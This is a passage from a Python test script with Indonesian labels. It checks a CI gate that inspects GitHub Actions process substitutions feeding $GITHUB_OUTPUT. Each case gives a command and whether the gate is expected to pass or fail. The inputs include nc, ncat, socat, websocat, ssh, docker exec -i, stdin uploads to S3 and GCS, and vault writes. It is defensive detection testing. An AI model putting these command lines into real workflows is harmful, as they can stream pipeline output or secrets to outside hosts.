                        '> >(borg --log-format "{level} {message}" create repo::arc -; cat >> "$GITHUB_OUTPUT")',
                        'borg --log-format sebelum sub tetap membaca stdin: gerbang gagal (Audit 3199)', False)

    skenario_substitusi(tmp, 'sub3199c',
                        '> >(borg --log-level=debug create repo::arc -; cat >> "$GITHUB_OUTPUT")',
                        'borg --log-level bentuk = sebelum sub tetap membaca stdin: gerbang gagal (Audit 3199)', False)

    skenario_substitusi(tmp, 'sub3199d',
                        '> >(borg --log-level debug create repo::arc /path; cat >> "$GITHUB_OUTPUT")',
                        'borg --log-level tanpa path - : gerbang lolos (Audit 3199)', True)

    skenario_substitusi(tmp, 'sub3098c',
                        '> >(pandoc --filter ./f; cat >> "$GITHUB_OUTPUT")',
                        'pandoc --filter menelan operand: gerbang gagal (Audit 3098)', False)

    skenario_substitusi(tmp, 'sub3098d',
                        '> >(gst-launch-1.0 filesrc location=/dev/stdin ! fakesink; cat >> "$GITHUB_OUTPUT")',
                        'gst filesrc location=/dev/stdin: gerbang gagal (Audit 3098)', False)

    # Audit 3096: sambungan signatur hanya untuk baris
    # berurutan di berkas asli. Skenario lintas: dua
    # commit - edit baris assertFalse di hunk awal +
    # ganti nama metode jauh di hunk lain; rentang
    # gabungannya tak boleh memunculkan 'assertFalse'
    # sebagai metode terhapus.
    klon_d = klon(tmp, "rentang3096lintas")
    p3096 = os.path.join(klon_d, "app", "src", "test",
                         "java", "com", "tasirin",
                         "vaultwardenhost", "S3096Test.java")
    with open(p3096, "w", encoding="utf-8") as f:
        f.write("package com.tasirin.vaultwardenhost;\n"
                "import static org.junit.Assert.assertFalse;\n"
                "public class S3096Test {\n"
                "    void awal() {\n"
                "        assertFalse(ServerService.cacheSesuaiPin(\"1.32.0\", \"x\"));\n"
                "        assertFalse(ServerService.cacheSesuaiPin(\"1.32.0\", null));\n"
                "    }\n"
                + "".join("    int pengisi%d;\n" % i
                          for i in range(40))
                + "    @Test\n"
                + "    public void flushPalsu3096() { }\n"
                "}\n")
    git(klon_d, "add", "-A")
    git(klon_d, "commit", "-qm", "test: dasar 3096")
    with open(p3096, encoding="utf-8") as f:
        isi3096 = f.read()
    isi3096 = isi3096.replace('\"1.32.0\"', '\"1.37.3\"')
    isi3096 = isi3096.replace("flushPalsu3096()", "flushPalsu3096Baru()")
    with open(p3096, "w", encoding="utf-8") as f:
        f.write(isi3096)
    with open(os.path.join(klon_d, "tools",
                           "bekas-hapusan.txt"), "a",
              encoding="utf-8") as f:
        f.write("flushPalsu3096\n")
    with open(os.path.join(klon_d, "CHANGELOG.md"), "a",
              encoding="utf-8") as f:
        f.write("\n")
    git(klon_d, "add", "-A")
    git(klon_d, "commit", "-qm", "test: edit + ganti nama 3096")
    rc, out = jalan(klon_d, [sys.executable, GERBANG,
                             "--rentang", "HEAD~2..HEAD"])
    periksa("rentang gabungan lintas hunk tak memalsukan "
            "metode terhapus (Audit 3096)",
            rc == 0 and "assertFalse" not in out)
    shutil.rmtree(klon_d, ignore_errors=True)

    # (Sambungan satu-hunk Audit 2903 tetap dikunci
    # skenario lama; skenario ini mengunci arah
    # sebaliknya: lintas hunk tak boleh tersambung.)

    skenario_substitusi(tmp, 'sub3065b',
                        '> >(7z x -si -so; cat >> "$GITHUB_OUTPUT")',
                        '7z x -si tanpa -t mati sebelum membaca: gerbang lolos (Audit 3065)', True)

    skenario_substitusi(tmp, 'sub1027',
                        '> >(docker exec -i kontainer perintah; cat >> "$GITHUB_OUTPUT")',
                        'docker exec -i meneruskan stdin: gerbang gagal (Audit 1898)', False)

    skenario_substitusi(tmp, 'sub1028',
                        '> >(podman run -i citra; cat >> "$GITHUB_OUTPUT")',
                        'podman run -i mengonsumsi stdin: gerbang gagal (Audit 1899)', False)

    skenario_substitusi(tmp, 'sub1029',
                        '> >(terraform console; cat >> "$GITHUB_OUTPUT")',
                        'terraform console membaca perintah dari stdin: gerbang gagal (Audit 1900)', False)

    skenario_substitusi(tmp, 'sub1030',
                        '> >(websocat ws://contoh.invalid; cat >> "$GITHUB_OUTPUT")',
                        'websocat klien sederhana meneruskan stdin: gerbang gagal (Audit 1901)', False)

    skenario_substitusi(tmp, 'sub1031',
                        '> >(redis-cli; cat >> "$GITHUB_OUTPUT")',
                        'redis-cli polos terpipa membaca perintah dari stdin: gerbang gagal (Audit 1902)', False)

    skenario_substitusi(tmp, 'sub1032',
                        '> >(psql -f -; cat >> "$GITHUB_OUTPUT")',
                        'psql -f - membaca stdin: gerbang gagal (Audit 1903)', False)

    skenario_substitusi(tmp, 'sub1033',
                        '> >(mysql db; cat >> "$GITHUB_OUTPUT")',
                        'mysql polos terpipa membaca stdin: gerbang gagal (Audit 1904)', False)

    skenario_substitusi(tmp, 'sub1034',
                        '> >(mariadb db; cat >> "$GITHUB_OUTPUT")',
                        'mariadb polos terpipa membaca stdin: gerbang gagal (Audit 1905)', False)

    skenario_substitusi(tmp, 'sub1035',
                        '> >(socat -u FILE:x STDIO; cat >> "$GITHUB_OUTPUT")',
                        'socat -u: sumber berkas, stdin tak dikonsumsi: gerbang lolos (Audit 1906)', True)

    skenario_substitusi(tmp, 'sub1036',
                        '> >(sftp -P - host; cat >> "$GITHUB_OUTPUT")',
                        "nilai '-' opsi sftp gugur parsing: gerbang lolos (Audit 1907)", True)

    skenario_substitusi(tmp, 'sub1037',
                        '> >(sftp host:berkas lokal; cat >> "$GITHUB_OUTPUT")',
                        'sftp host:berkas lokal mode unduh otomatis: gerbang lolos (Audit 1908)', True)

    skenario_substitusi(tmp, 'sub1038',
                        '> >(nc -I 10; cat >> "$GITHUB_OUTPUT")',
                        '-I nc bernilai - tanpa host ia galat: gerbang lolos (Audit 1909)', True)

    skenario_substitusi(tmp, 'sub1039',
                        '> >(ncat --recv-only host 80; cat >> "$GITHUB_OUTPUT")',
                        'ncat --recv-only tak meneruskan stdin: gerbang lolos (Audit 1910)', True)

    skenario_substitusi(tmp, 'sub1040',
                        '> >(ssh host -p; cat >> "$GITHUB_OUTPUT")',
                        'opsi ssh menggantung sesudah tujuan galat: gerbang lolos (Audit 1911)', True)

    skenario_substitusi(tmp, 'sub1041',
                        '> >(ssh -- -n; cat >> "$GITHUB_OUTPUT")',
                        "'-n' sesudah -- bukan tujuan ssh: gerbang lolos (Audit 1912)", True)

    skenario_substitusi(tmp, 'sub1042',
                        '> >(psql -c x -f -; cat >> "$GITHUB_OUTPUT")',
                        'psql memproses -c/-f berurutan: -f - tetap membaca: gerbang gagal (Audit 1913)', False)

    skenario_substitusi(tmp, 'sub3224',
                        '> >(psql --command="SELECT 1"; cat >> "$GITHUB_OUTPUT")',
                        'psql --command= menekan stdin: gerbang lolos (Audit 3224)', True)

    skenario_substitusi(tmp, 'sub3224b',
                        '> >(psql --file=script.sql; cat >> "$GITHUB_OUTPUT")',
                        'psql --file= menekan stdin: gerbang lolos (Audit 3224)', True)

    skenario_substitusi(tmp, 'sub3224c',
                        '> >(psql -cSELECT 1; cat >> "$GITHUB_OUTPUT")',
                        'psql -c merekat menekan stdin: gerbang lolos (Audit 3224)', True)

    skenario_substitusi(tmp, 'sub3224d',
                        '> >(psql --file=-; cat >> "$GITHUB_OUTPUT")',
                        'psql --file=- membaca stdin: gerbang gagal (Audit 3224)', False)

    skenario_substitusi(tmp, 'sub1043',
                        '> >(mysql --execute=select; cat >> "$GITHUB_OUTPUT")',
                        '--execute= mysql menjalankan lalu keluar: gerbang lolos (Audit 1914)', True)

    skenario_substitusi(tmp, 'sub1044',
                        '> >(mariadb --execute=select; cat >> "$GITHUB_OUTPUT")',
                        '--execute= mariadb menjalankan lalu keluar: gerbang lolos (Audit 1915)', True)

    skenario_substitusi(tmp, 'sub1045',
                        '> >(docker exec --interactive x c; cat >> "$GITHUB_OUTPUT")',
                        '--interactive docker meneruskan stdin: gerbang gagal (Audit 1916)', False)

    skenario_substitusi(tmp, 'sub1046',
                        '> >(docker exec x grep -i pola berkas; cat >> "$GITHUB_OUTPUT")',
                        "'-i' wilayah perintah docker bukan bendera: gerbang lolos (Audit 1918)", True)

    skenario_substitusi(tmp, 'sub1047',
                        '> >(docker run -w/dir citra; cat >> "$GITHUB_OUTPUT")',
                        'bundel -w docker bernilai bukan -i: gerbang lolos (Audit 1921)', True)

    skenario_substitusi(tmp, 'sub1048',
                        '> >(podman run --interactive citra; cat >> "$GITHUB_OUTPUT")',
                        '--interactive podman meneruskan stdin: gerbang gagal (Audit 1917)', False)

    skenario_substitusi(tmp, 'sub1049',
                        '> >(kubectl exec pod -- grep -i x; cat >> "$GITHUB_OUTPUT")',
                        "'-i' sesudah -- kubectl milik perintah: gerbang lolos (Audit 1919)", True)

    skenario_substitusi(tmp, 'sub1050',
                        '> >(kubectl exec -cinit pod -- c; cat >> "$GITHUB_OUTPUT")',
                        'bundel -c kubectl bernilai bukan -i: gerbang lolos (Audit 1920)', True)

    skenario_substitusi(tmp, 'sub1051',
                        '> >(mosquitto_pub -t t -sl; cat >> "$GITHUB_OUTPUT")',
                        'bundel -sl mosquitto_pub mode stdin: gerbang gagal (Audit 1922)', False)

    skenario_substitusi(tmp, 'sub1052',
                        '> >(redis-cli -a -x get k; cat >> "$GITHUB_OUTPUT")',
                        "'-x' nilai -a redis-cli bukan saklar: gerbang lolos (Audit 1923)", True)

    skenario_substitusi(tmp, 'sub1053',
                        '> >(nerdctl run -i citra; cat >> "$GITHUB_OUTPUT")',
                        'nerdctl run -i meneruskan stdin: gerbang gagal (Audit 1926)', False)

    skenario_substitusi(tmp, 'sub1054',
                        '> >(oc exec -i pod -- c; cat >> "$GITHUB_OUTPUT")',
                        'oc exec -i meneruskan stdin: gerbang gagal (Audit 1927)', False)

    skenario_substitusi(tmp, 'sub1055',
                        '> >(consul kv put kunci -; cat >> "$GITHUB_OUTPUT")',
                        "consul kv put '-' membaca nilai dari stdin: gerbang gagal (Audit 1928)", False)

    skenario_substitusi(tmp, 'sub3127',
                        '> >(consul --http-addr http://127.0.0.1:8500 kv put kunci -; cat >> "$GITHUB_OUTPUT")',
                        "consul --http-addr sebelum sub tetap membaca stdin: gerbang gagal (Audit 3127)", False)

    skenario_substitusi(tmp, 'sub3160',
                        '> >(consul -token tok kv put kunci -; cat >> "$GITHUB_OUTPUT")',
                        "consul -token satu-dash sebelum sub tetap membaca stdin: gerbang gagal (Audit 3160)", False)

    skenario_substitusi(tmp, 'sub3160b',
                        '> >(consul -tls kv put kunci -; cat >> "$GITHUB_OUTPUT")',
                        "consul -tls bool satu-dash sebelum sub tetap membaca stdin: gerbang gagal (Audit 3160)", False)

    skenario_substitusi(tmp, 'sub3198',
                        '> >(consul --tls-skip-verify kv put kunci -; cat >> "$GITHUB_OUTPUT")',
                        "consul --tls-skip-verify bool sebelum sub tetap membaca stdin: gerbang gagal (Audit 3198)", False)

    skenario_substitusi(tmp, 'sub3198b',
                        '> >(consul -tls-skip-verify kv put kunci -; cat >> "$GITHUB_OUTPUT")',
                        "consul -tls-skip-verify satu-dash sebelum sub tetap membaca stdin: gerbang gagal (Audit 3198)", False)

    skenario_substitusi(tmp, 'sub3198c',
                        '> >(consul --tls-skip-verify=true kv put kunci -; cat >> "$GITHUB_OUTPUT")',
                        "consul --tls-skip-verify bentuk = sebelum sub tetap membaca stdin: gerbang gagal (Audit 3198)", False)

    skenario_substitusi(tmp, 'sub3198d',
                        '> >(consul --tls-skip-verify kv put kunci nilai; cat >> "$GITHUB_OUTPUT")',
                        'consul --tls-skip-verify tanpa nilai - : gerbang lolos (Audit 3198)', True)

    skenario_substitusi(tmp, 'sub1056',
                        '> >(vault kv put jalur -; cat >> "$GITHUB_OUTPUT")',
                        "vault kv put '-' membaca nilai dari stdin: gerbang gagal (Audit 1929)", False)

    skenario_substitusi(tmp, 'sub1057',
                        '> >(etcdctl put kunci; cat >> "$GITHUB_OUTPUT")',
                        'etcdctl put tanpa nilai membaca stdin: gerbang gagal (Audit 1930)', False)

    skenario_substitusi(tmp, 'sub1058',
                        '> >(gh api --input -; cat >> "$GITHUB_OUTPUT")',
                        'gh api --input - membaca badan dari stdin: gerbang gagal (Audit 1931)', False)

    skenario_substitusi(tmp, 'sub1059',
                        '> >(glab api --input -; cat >> "$GITHUB_OUTPUT")',
                        'glab api --input - membaca badan dari stdin: gerbang gagal (Audit 1932)', False)

    skenario_substitusi(tmp, 'sub3196',
                        '> >(glab api repos/foo --field=bar=@-; cat >> "$GITHUB_OUTPUT")',
                        'glab api --field=bar=@- membaca badan dari stdin: gerbang gagal (Audit 3196)', False)

    skenario_substitusi(tmp, 'sub3196b',
                        '> >(glab api repos/foo -Fbar=@-; cat >> "$GITHUB_OUTPUT")',
                        'glab api -Fbar=@- merekat membaca badan dari stdin: gerbang gagal (Audit 3196)', False)

    skenario_substitusi(tmp, 'sub3196c',
                        '> >(glab api repos/foo -F bar=@-; cat >> "$GITHUB_OUTPUT")',
                        'glab api -F bar=@- bentuk pisah: gerbang gagal (Audit 3196)', False)

    skenario_substitusi(tmp, 'sub3196d',
                        '> >(glab api --field=foo=@file; cat >> "$GITHUB_OUTPUT")',
                        'glab api --field=foo=@berkas membaca berkas: gerbang lolos (Audit 3196)', True)

    skenario_substitusi(tmp, 'sub3196e',
                        '> >(glab api -Ffoo=@file; cat >> "$GITHUB_OUTPUT")',
                        'glab api -Ffoo=@berkas merekat membaca berkas: gerbang lolos (Audit 3196)', True)

    skenario_substitusi(tmp, 'sub3196f',
                        '> >(glab api --field foo=bar; cat >> "$GITHUB_OUTPUT")',
                        'glab api --field nilai biasa: gerbang lolos (Audit 3196)', True)

    skenario_substitusi(tmp, 'sub1060',
                        '> >(clickhouse-client; cat >> "$GITHUB_OUTPUT")',
                        'clickhouse-client polos membaca query dari stdin: gerbang gagal (Audit 1933)', False)

    skenario_substitusi(tmp, 'sub1061',
                        '> >(aws s3 cp - s3://bkt/k; cat >> "$GITHUB_OUTPUT")',
                        "aws s3 cp dari '-' mengunggah stdin: gerbang gagal (Audit 1934)", False)

    skenario_substitusi(tmp, 'sub1062',
                        '> >(gsutil cp - gs://bkt/k; cat >> "$GITHUB_OUTPUT")',
                        "gsutil cp dari '-' mengunggah stdin: gerbang gagal (Audit 1935)", False)

    skenario_substitusi(tmp, 'sub3163',
                        '> >(gsutil -u P cp - gs://bkt/k; cat >> "$GITHUB_OUTPUT")',
                        "gsutil -u sebelum cp dari '-': gerbang gagal (Audit 3163)", False)

    skenario_substitusi(tmp, 'sub1063',
                        '> >(gcloud storage cp - gs://bkt/k; cat >> "$GITHUB_OUTPUT")',
                        "gcloud storage cp dari '-' mengunggah stdin: gerbang gagal (Audit 1936)", False)

    skenario_substitusi(tmp, 'sub3128',
                        '> >(gcloud --verbosity debug storage cp - gs://bkt/k; cat >> "$GITHUB_OUTPUT")',
                        "gcloud --verbosity sebelum sub tetap mengunggah stdin: gerbang gagal (Audit 3128)", False)

    skenario_substitusi(tmp, 'sub3161',
                        '> >(gcloud --billing-project P storage cp - gs://bkt/k; cat >> "$GITHUB_OUTPUT")',
                        "gcloud --billing-project sebelum sub tetap mengunggah stdin: gerbang gagal (Audit 3161)", False)

    skenario_substitusi(tmp, 'sub3161b',
                        '> >(gcloud --flatten k storage cp -I gs://bkt/k; cat >> "$GITHUB_OUTPUT")',
                        "gcloud --flatten sebelum sub -I tetap membaca stdin: gerbang gagal (Audit 3161)", False)

    skenario_substitusi(tmp, 'sub3197',
                        '> >(gcloud --credential-file-override /tmp/creds storage cp - gs://bkt/k; cat >> "$GITHUB_OUTPUT")',
                        "gcloud --credential-file-override sebelum sub tetap mengunggah stdin: gerbang gagal (Audit 3197)", False)

    skenario_substitusi(tmp, 'sub3197b',
                        '> >(gcloud --credential-file-override=/tmp/creds storage cp - gs://bkt/k; cat >> "$GITHUB_OUTPUT")',
                        "gcloud --credential-file-override bentuk = tetap mengunggah stdin: gerbang gagal (Audit 3197)", False)

    skenario_substitusi(tmp, 'sub3197c',
                        '> >(gcloud -I --credential-file-override /tmp/creds storage cp; cat >> "$GITHUB_OUTPUT")',
                        "gcloud -I dengan --credential-file-override sebelum sub tetap membaca stdin: gerbang gagal (Audit 3197)", False)

    skenario_substitusi(tmp, 'sub3197d',
                        '> >(gcloud --credential-file-override /tmp/creds storage cp file gs://bkt/k; cat >> "$GITHUB_OUTPUT")',
                        'gcloud --credential-file-override tanpa sumber - : gerbang lolos (Audit 3197)', True)

    skenario_substitusi(tmp, 'sub1064',
                        '> >(buildah build --stdin ctx; cat >> "$GITHUB_OUTPUT")',
                        'buildah build --stdin meneruskan stdin: gerbang gagal (Audit 1937)', False)

    skenario_substitusi(tmp, 'sub3201',
                        '> >(buildah --hooks-dir /etc/x build --stdin ctx; cat >> "$GITHUB_OUTPUT")',
                        'buildah --hooks-dir sebelum sub tetap meneruskan stdin: gerbang gagal (Audit 3201)', False)

    skenario_substitusi(tmp, 'sub3201b',
                        '> >(buildah --cpu-profile /tmp/cpu.out build --stdin ctx; cat >> "$GITHUB_OUTPUT")',
                        'buildah --cpu-profile sebelum sub tetap meneruskan stdin: gerbang gagal (Audit 3201)', False)

    skenario_substitusi(tmp, 'sub3201c',
                        '> >(buildah --userns-gid-map-group 0:1:1 build --stdin ctx; cat >> "$GITHUB_OUTPUT")',
                        'buildah --userns-gid-map-group sebelum sub tetap meneruskan stdin: gerbang gagal (Audit 3201)', False)

    skenario_substitusi(tmp, 'sub3201d',
                        '> >(buildah --cpu-profile --stdin build ctx; cat >> "$GITHUB_OUTPUT")',
                        '--stdin sebagai nilai --cpu-profile buildah: gerbang lolos (Audit 3201)', True)

    skenario_substitusi(tmp, 'sub3201e',
                        '> >(buildah --memory-profile /tmp/m.out build --stdin ctx; cat >> "$GITHUB_OUTPUT")',
                        'buildah --memory-profile sebelum sub tetap meneruskan stdin: gerbang gagal (Audit 3201)', False)

    skenario_substitusi(tmp, 'sub3201f',
                        '> >(buildah --cpu-profile /tmp/cpu.out build ctx; cat >> "$GITHUB_OUTPUT")',
                        'buildah --cpu-profile tanpa --stdin: gerbang lolos (Audit 3201)', True)

    skenario_substitusi(tmp, 'sub1065',
                        '> >(skopeo copy docker-archive:/dev/stdin docker://x; cat >> "$GITHUB_OUTPUT")',
                        'skopeo copy dari /dev/stdin membaca aliran: gerbang gagal (Audit 1938)', False)

    skenario_substitusi(tmp, 'sub3159',
                        '> >(skopeo --tls-details /tmp/x copy docker-archive:/dev/stdin docker://x; cat >> "$GITHUB_OUTPUT")',
                        'skopeo --tls-details sebelum sub tetap membaca stdin: gerbang gagal (Audit 3159)', False)

    skenario_substitusi(tmp, 'sub3126',
                        '> >(skopeo --override-arch amd64 copy docker-archive:/dev/stdin docker://x; cat >> "$GITHUB_OUTPUT")',
                        'skopeo --override-arch sebelum sub tetap membaca stdin: gerbang gagal (Audit 3126)', False)

    skenario_substitusi(tmp, 'sub3200',
                        '> >(skopeo --cert-dir /etc/certs copy docker-archive:/dev/stdin docker://x; cat >> "$GITHUB_OUTPUT")',
                        'skopeo --cert-dir sebelum sub tetap membaca stdin: gerbang gagal (Audit 3200)', False)

    skenario_substitusi(tmp, 'sub3200b',
                        '> >(skopeo copy --src-cert-dir /etc/certs docker-archive:/dev/stdin docker://x; cat >> "$GITHUB_OUTPUT")',
                        'skopeo copy --src-cert-dir tetap membaca stdin: gerbang gagal (Audit 3200)', False)

    skenario_substitusi(tmp, 'sub3200c',
                        '> >(skopeo copy --authfile /x docker-archive:/dev/stdin docker://x; cat >> "$GITHUB_OUTPUT")',
                        'skopeo copy --authfile tetap membaca stdin: gerbang gagal (Audit 3200)', False)

    skenario_substitusi(tmp, 'sub3200d',
                        '> >(skopeo copy --src-creds u:p docker-archive:/dev/stdin docker://x; cat >> "$GITHUB_OUTPUT")',
                        'skopeo copy --src-creds tetap membaca stdin: gerbang gagal (Audit 3200)', False)

    skenario_substitusi(tmp, 'sub3200e',
                        '> >(skopeo copy -f oci docker-archive:/dev/stdin docker://x; cat >> "$GITHUB_OUTPUT")',
                        'skopeo copy -f tetap membaca stdin: gerbang gagal (Audit 3200)', False)

    skenario_substitusi(tmp, 'sub3200f',
                        '> >(skopeo copy --sign-by key --multi-arch all docker-archive:/dev/stdin docker://x; cat >> "$GITHUB_OUTPUT")',
                        'skopeo copy --sign-by + --multi-arch tetap membaca stdin: gerbang gagal (Audit 3200)', False)

    skenario_substitusi(tmp, 'sub3200g',
                        '> >(skopeo copy --retry-times 3 --dest-compress-format zstd docker-archive:/dev/stdin docker://x; cat >> "$GITHUB_OUTPUT")',
                        'skopeo copy --retry-times + --dest-compress-format tetap membaca stdin: gerbang gagal (Audit 3200)', False)

    skenario_substitusi(tmp, 'sub3200h',
                        '> >(skopeo --registries-conf /etc/r.conf copy docker-archive:/dev/stdin docker://x; cat >> "$GITHUB_OUTPUT")',
                        'skopeo --registries-conf sebelum sub tetap membaca stdin: gerbang gagal (Audit 3200)', False)

    skenario_substitusi(tmp, 'sub3200i',
                        '> >(skopeo copy docker://a docker://b; cat >> "$GITHUB_OUTPUT")',
                        'skopeo copy sumber biasa tak membaca stdin: gerbang lolos (Audit 3200)', True)

    skenario_substitusi(tmp, 'sub1066',
                        '> >(sqlite3 -version; cat >> "$GITHUB_OUTPUT")',
                        '-version sqlite3 informasional strip-tunggal: gerbang lolos (Audit 1939)', True)

    skenario_substitusi(tmp, 'sub1067',
                        '> >(crictl exec -i id perintah; cat >> "$GITHUB_OUTPUT")',
                        'crictl exec -i meneruskan stdin: gerbang gagal (Audit 1940)', False)

    skenario_substitusi(tmp, 'sub1068',
                        '> >(clickhouse-client --query select; cat >> "$GITHUB_OUTPUT")',
                        'clickhouse --query tetap menambahkan stdin: gerbang gagal (Audit 1941)', False)

    skenario_substitusi(tmp, 'sub1069',
                        '> >(aws --region x s3 cp - s3://b/k; cat >> "$GITHUB_OUTPUT")',
                        "aws opsi global sebelum s3 cp dari '-': gerbang gagal (Audit 1942)", False)

    skenario_substitusi(tmp, 'sub3162',
                        '> >(aws --color off s3 cp - s3://b/k; cat >> "$GITHUB_OUTPUT")',
                        "aws --color sebelum s3 cp dari '-': gerbang gagal (Audit 3162)", False)

    skenario_substitusi(tmp, 'sub1070',
                        '> >(mysql -psecret db; cat >> "$GITHUB_OUTPUT")',
                        "'e' di nilai -p mysql bukan -e: gerbang gagal menguras (Audit 1943)", False)

    skenario_substitusi(tmp, 'sub1071',
                        '> >(mariadb -psecret db; cat >> "$GITHUB_OUTPUT")',
                        "'e' di nilai -p mariadb bukan -e: gerbang gagal menguras (Audit 1944)", False)

    skenario_substitusi(tmp, 'sub1072',
                        '> >(consul kv put - kunci; cat >> "$GITHUB_OUTPUT")',
                        "'-' posisi kunci consul bukan stdin: gerbang lolos (Audit 1945)", True)

    skenario_substitusi(tmp, 'sub1073',
                        '> >(mosquitto_pub -t -s; cat >> "$GITHUB_OUTPUT")',
                        "'-s' nilai -t mosquitto bukan mode stdin: gerbang lolos (Audit 1946)", True)

    skenario_substitusi(tmp, 'sub1074',
                        '> >(vault kv put jalur catatan=teks=-; cat >> "$GITHUB_OUTPUT")',
                        "nilai vault berakhiran '=-' di tengah bukan stdin: gerbang lolos (Audit 1947)", True)

    skenario_substitusi(tmp, 'sub3195',
                        '> >(vault kv put secret/foo bar=@-; cat >> "$GITHUB_OUTPUT")',
                        'vault kv put kunci=@- membaca nilai dari stdin: gerbang gagal (Audit 3195)', False)

    skenario_substitusi(tmp, 'sub3195b',
                        '> >(vault write secret/foo bar=@-; cat >> "$GITHUB_OUTPUT")',
                        'vault write kunci=@- membaca nilai dari stdin: gerbang gagal (Audit 3195)', False)

    skenario_substitusi(tmp, 'sub3195c',
                        '> >(vault kv put secret/foo bar=@- baz=@-; cat >> "$GITHUB_OUTPUT")',
                        'vault kv put dua kunci=@- membaca nilai dari stdin: gerbang gagal (Audit 3195)', False)

    skenario_substitusi(tmp, 'sub3195d',
                        '> >(vault kv put secret/foo bar=@file.txt; cat >> "$GITHUB_OUTPUT")',
                        'vault kv put kunci=@berkas membaca berkas, bukan stdin: gerbang lolos (Audit 3195)', True)

    skenario_substitusi(tmp, 'sub3195e',
                        '> >(vault kv put secret/foo bar=@-file; cat >> "$GITHUB_OUTPUT")',
                        'vault kv put kunci=@-file bukan stdin persis: gerbang lolos (Audit 3195)', True)

    skenario_substitusi(tmp, 'sub3195f',
                        '> >(vault kv get secret/foo; cat >> "$GITHUB_OUTPUT")',
                        'vault kv get tak membaca stdin: gerbang lolos (Audit 3195)', True)

    skenario_substitusi(tmp, 'sub1075',
                        '> >(crictl exec -c -i id perintah; cat >> "$GITHUB_OUTPUT")',
                        'opsi tak dikenal crictl galat parsing: gerbang lolos (Audit 1948)', True)

    skenario_substitusi(tmp, 'sub1076',
                        '> >(gh --hostname ghexample --input - auth; cat >> "$GITHUB_OUTPUT")',
                        '--input gh di luar konteks sub-perintah bukan saklar: gerbang lolos (Audit 1949)', True)

    skenario_substitusi(tmp, 'sub1077',
                        '> >(rclone rcat jauh:berkas; cat >> "$GITHUB_OUTPUT")',
                        'rclone rcat menyalin stdin: gerbang gagal (Audit 1950)', False)

    skenario_substitusi(tmp, 'sub1078',
                        '> >(restic backup --stdin; cat >> "$GITHUB_OUTPUT")',
                        'restic backup --stdin membaca stdin: gerbang gagal (Audit 1951)', False)

    skenario_substitusi(tmp, 'sub1079',
                        '> >(borg create repo::arsip -; cat >> "$GITHUB_OUTPUT")',
                        "borg create path '-' membaca stdin: gerbang gagal (Audit 1952)", False)

    skenario_substitusi(tmp, 'sub1080',
                        '> >(ipfs dag put; cat >> "$GITHUB_OUTPUT")',
                        'ipfs dag put membaca stdin: gerbang gagal (Audit 1953)', False)

    skenario_substitusi(tmp, 'sub1081',
                        '> >(rsync --exclude-from=- src dst; cat >> "$GITHUB_OUTPUT")',
                        'rsync --exclude-from=- membaca daftar dari stdin: gerbang gagal (Audit 1954)', False)

    skenario_substitusi(tmp, 'sub1082',
                        '> >(mysql -h -e x db; cat >> "$GITHUB_OUTPUT")',
                        "'-e' nilai -h mysql bukan -e: gerbang gagal menguras (Audit 1955)", False)

    skenario_substitusi(tmp, 'sub1083',
                        '> >(mariadb -u -e db; cat >> "$GITHUB_OUTPUT")',
                        "'-e' nilai -u mariadb bukan -e: gerbang gagal menguras (Audit 1956)", False)

    skenario_substitusi(tmp, 'sub1084',
                        '> >(rclone rcat; cat >> "$GITHUB_OUTPUT")',
                        'rclone rcat tanpa tujuan galat: gerbang lolos (Audit 1957)', True)

    skenario_substitusi(tmp, 'sub1085',
                        '> >(rclone --files-from daftar rcat jauh:x; cat >> "$GITHUB_OUTPUT")',
                        'opsi global rclone tak merusak sub: gerbang gagal (Audit 1958)', False)

    skenario_substitusi(tmp, 'sub1086',
                        '> >(restic --repo x backup --stdin; cat >> "$GITHUB_OUTPUT")',
                        'opsi global restic tak merusak sub: gerbang gagal (Audit 1959)', False)

    skenario_substitusi(tmp, 'sub3166',
                        '> >(restic --repository-file /tmp/r backup --stdin; cat >> "$GITHUB_OUTPUT")',
                        'restic --repository-file sebelum backup --stdin: gerbang gagal (Audit 3166)', False)

    skenario_substitusi(tmp, 'sub1087',
                        '> >(restic backup --stdin=true; cat >> "$GITHUB_OUTPUT")',
                        '--stdin=true restic membaca stdin: gerbang gagal (Audit 1960)', False)

    skenario_substitusi(tmp, 'sub1088',
                        '> >(ipfs --api /ip4/x add; cat >> "$GITHUB_OUTPUT")',
                        'opsi global ipfs tak merusak sub: gerbang gagal (Audit 1961)', False)

    skenario_substitusi(tmp, 'sub3202',
                        '> >(ipfs add --cid-version 1; cat >> "$GITHUB_OUTPUT")',
                        'ipfs add --cid-version tetap membaca stdin: gerbang gagal (Audit 3202)', False)

    skenario_substitusi(tmp, 'sub3202b',
                        '> >(ipfs --timeout 30s add; cat >> "$GITHUB_OUTPUT")',
                        'ipfs --timeout global sebelum sub tetap membaca stdin: gerbang gagal (Audit 3202)', False)

    skenario_substitusi(tmp, 'sub3202c',
                        '> >(ipfs dag put --store-codec dag-cbor; cat >> "$GITHUB_OUTPUT")',
                        'ipfs dag put --store-codec tetap membaca stdin: gerbang gagal (Audit 3202)', False)

    skenario_substitusi(tmp, 'sub3202d',
                        '> >(ipfs add --hash sha2-256; cat >> "$GITHUB_OUTPUT")',
                        'ipfs add --hash tetap membaca stdin: gerbang gagal (Audit 3202)', False)

    skenario_substitusi(tmp, 'sub3202e',
                        '> >(ipfs block put --mhtype sha2-256; cat >> "$GITHUB_OUTPUT")',
                        'ipfs block put --mhtype tetap membaca stdin: gerbang gagal (Audit 3202)', False)

    skenario_substitusi(tmp, 'sub3202f',
                        '> >(ipfs add --inline-limit 32; cat >> "$GITHUB_OUTPUT")',
                        'ipfs add --inline-limit tetap membaca stdin: gerbang gagal (Audit 3202)', False)

    skenario_substitusi(tmp, 'sub3202g',
                        '> >(ipfs block put --format raw; cat >> "$GITHUB_OUTPUT")',
                        'ipfs block put --format tetap membaca stdin: gerbang gagal (Audit 3202)', False)

    skenario_substitusi(tmp, 'sub3202h',
                        '> >(ipfs add -s size-1024; cat >> "$GITHUB_OUTPUT")',
                        'ipfs add -s chunker tetap membaca stdin: gerbang gagal (Audit 3202)', False)

    skenario_substitusi(tmp, 'sub3202i',
                        '> >(ipfs add --cid-version 1 file.txt; cat >> "$GITHUB_OUTPUT")',
                        'ipfs add --cid-version dengan berkas: gerbang lolos (Audit 3202)', True)

    skenario_substitusi(tmp, 'sub1089',
                        '> >(ipfs dag put berkas.json; cat >> "$GITHUB_OUTPUT")',
                        'dag put berkas membaca berkas: gerbang lolos (Audit 1962)', True)

    skenario_substitusi(tmp, 'sub1090',
                        '> >(ipfs block put berkas; cat >> "$GITHUB_OUTPUT")',
                        'block put berkas membaca berkas: gerbang lolos (Audit 1963)', True)

    skenario_substitusi(tmp, 'sub1091',
